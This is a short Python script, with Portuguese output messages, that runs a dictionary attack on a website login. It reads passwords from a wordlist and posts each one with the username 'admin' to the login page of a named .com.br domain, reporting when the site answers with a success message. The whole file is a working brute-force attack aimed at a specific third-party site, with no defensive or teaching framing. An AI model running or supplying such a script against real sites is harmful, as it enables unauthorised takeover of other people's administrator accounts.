import requests

with open('wordlist.txt', 'r') as file:
    wordlist = file.read().splitlines()

    for word in wordlist:
        data = {'username': 'admin', 'password': word}
        response = requests.post('http://ralphsonato.com.br/login', data=data)
        if "Login bem sucedido" in response.text:
            print(f"Senha {word} encontrada:")
        else:
            print(f"Senha incorreta: {word}")
